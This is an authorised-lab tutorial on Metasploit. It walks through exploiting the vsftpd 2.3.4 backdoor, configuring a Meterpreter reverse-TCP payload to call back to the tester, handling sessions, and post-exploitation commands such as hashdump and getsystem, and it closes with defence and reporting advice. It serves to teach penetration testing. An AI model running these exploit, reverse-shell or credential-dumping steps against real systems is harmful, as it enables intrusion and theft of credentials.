## Know — Foundations and terminology

Metasploit Framework is a collection of exploits, payloads, encoders, auxiliary scanners and post-exploitation modules with a common command interface. You use it after enumeration has identified a specific service and likely vulnerability. The framework does not choose the target or verify the finding for you; the skill is selecting the right module, setting options correctly, choosing a compatible payload and interpreting sessions.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **Module** | A component such as an exploit, auxiliary scanner, payload or post-exploitation tool. |
| **RHOSTS/RPORT** | The target host(s) and port an exploit or scanner acts on. |
| **LHOST/LPORT** | The tester's callback address and port for a reverse payload. |
| **Payload** | The code that runs after exploitation, such as a reverse shell or Meterpreter. |
| **Meterpreter** | An advanced in-memory payload with built-in commands for file, process and network actions. |
| **Rank** | A module quality indicator such as Excellent, Great, Good or Normal. |

### The framework is a database, not magic

Metasploit is a collection of exploits, payloads and post-exploitation modules
with a consistent interface. The skill is not memorising modules; it is
searching the database, configuring options correctly and reading the output.

This tutorial covers the workflow from `msfconsole` to a session, and the
habits that keep you from spraying exploits at the wrong target.

### Learning objectives

- Search and select modules responsibly.
- Configure options and payloads correctly.
- Run an exploit and handle a session.
- Use `searchsploit` for quick lookups.
- Document what you ran and why.

### Prerequisites

- Metasploit Framework installed (Kali Linux, or `apt install metasploit-framework`).
- A lab target with a known vulnerability.
- `nmap` for service enumeration.
- Permission to exploit the target.

## Understand — How it works under the hood

An exploit module delivers a payload to a vulnerable service. Reverse payloads make the target connect back to LHOST:LPORT, so your listener must be reachable through the VPN or network. Bind payloads make the target listen, which firewalls often block. Options tell the module where to connect and which target variant to use. On success, the handler creates a session. Meterpreter runs in memory and offers commands such as sysinfo, getuid and hashdump, but it may be flagged by antivirus and is less stable than a normal shell on some systems.

### How it works, step by step

1. **Search.** Use search with the service name, CVE or platform type and read the module info.
2. **Select.** Run use <module> and inspect show options and show payloads.
3. **Configure.** Set RHOSTS, RPORT, payload, LHOST and LPORT; verify with show options.
4. **Check and run.** Use check if supported, then exploit and watch the handler output.
5. **Interact and document.** List sessions, interact, confirm privilege and record the exact module and options.

## Practice — Step-by-step walkthrough

> Work only in an authorised lab or within a written scope. Use test accounts and test data, keep the request rate low, and stop once you have enough evidence to prove the point.

### Step 1 — Start msfconsole

```bash
msfconsole
```

First run may take a minute while the database initialises. You will see the
`msf6 >` prompt.

### Step 2 — Search for a module

Use `search` with keywords, not CVE numbers you have not verified:

```text
msf6 > search vsftpd
msf6 > search type:exploit platform:linux
```

The output lists modules with their rank. Prefer modules with a higher rank
(Excellent, Great) and a description that matches your target's version.

To see details before using one:

```text
msf6 > info exploit/unix/ftp/vsftpd_234_backdoor
```

Read the description, the required options and the payloads it supports.

### Step 3 — Select and configure

```text
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 > show options
```

Set the required options:

```text
msf6 > set RHOSTS 10.10.10.5
msf6 > set RPORT 21
```

If the module needs a payload, check `show payloads` and set one:

```text
msf6 > set PAYLOAD linux/x86/meterpreter/reverse_tcp
msf6 > set LHOST your-vpn-ip
msf6 > set LPORT 4444
```

### Step 4 — Run the exploit

```text
msf6 > run
```

Or `exploit` for a foreground run. Watch the output:

- `[*] Started reverse TCP handler` means your listener is ready.
- `[*] Sending exploit...` means the payload was delivered.
- `[*] Meterpreter session 1 opened` means you have a shell.

If it fails, read the error. Common causes: wrong version, wrong port, target
patched, or payload blocked by a firewall.

### Step 5 — Work with a session

Once you have a session:

```text
msf6 exploit(...) > sessions -l
msf6 exploit(...) > sessions -i 1
```

Inside Meterpreter:

```text
meterpreter > sysinfo
meterpreter > getuid
meterpreter > shell
```

`sysinfo` tells you the OS and architecture. `getuid` tells you the user. `shell`
drops you into a normal shell for commands the framework does not wrap.

### Step 6 — searchsploit for quick lookups

Before firing a Metasploit module, check if a simpler exploit exists:

```bash
searchsploit vsftpd 2.3.4
```

`searchsploit` searches the Exploit-DB mirror installed with Metasploit. It is
faster than `search` for a known version, and it shows manual exploits that
Metasploit does not wrap.

### Step 7 — Post-exploitation (carefully)

Once you have a session, decide what you need:

- `getsystem` tries privilege escalation (Windows).
- `hashdump` dumps local hashes (needs SYSTEM).
- `migrate` moves the session to a more stable process.

Do not run every post module. Each one is noisy and can crash the target.
Document what you ran and what it returned.

## Master — Advanced edge cases, chaining and defense

Professionals verify prerequisites before running an exploit. They check the target version, port, architecture and mitigations, and prefer a manual or public exploit when it is cleaner or less disruptive. They understand database workspace tracking, resource scripts for repeatable setup and logging. They use Meterpreter selectively and know how to background and re-enter sessions. They do not run every post module: each is noisy or risky. In reports, they describe the vulnerable service, the exploit path, proof and remediation rather than just naming a module.

### Defense and remediation

- Patch known vulnerabilities, retire unsupported services and restrict remote access to management ports.
- Enable endpoint detection and network monitoring for exploit and Meterpreter behaviour.
- Segment networks so a foothold on one host cannot reach management interfaces everywhere.

### Common mistakes

- Running `search` with a CVE you have not confirmed on the target.
- Forgetting to set `LHOST` to your VPN IP, so the payload cannot call back.
- Using a payload that does not match the target architecture.
- Leaving sessions open after the test.
- Treating a successful exploit as the end; you still need to prove impact.

### Practice lab

1. Start `msfconsole` and search for a module matching a lab service.
2. Read `info` for two candidate modules and choose one.
3. Configure `RHOSTS`, `RPORT`, `LHOST` and `LPORT`.
4. Run the exploit and confirm a session opens.
5. Run `sysinfo`, `getuid` and `shell` inside the session.
6. Use `searchsploit` to find a manual exploit for the same service and note
the difference.

### Further reading

- Metasploit Unleashed — https://www.offsec.com/metasploit-unleashed/
- Rapid7 Metasploit documentation — https://docs.rapid7.com/metasploit/
- Exploit-DB — https://www.exploit-db.com/
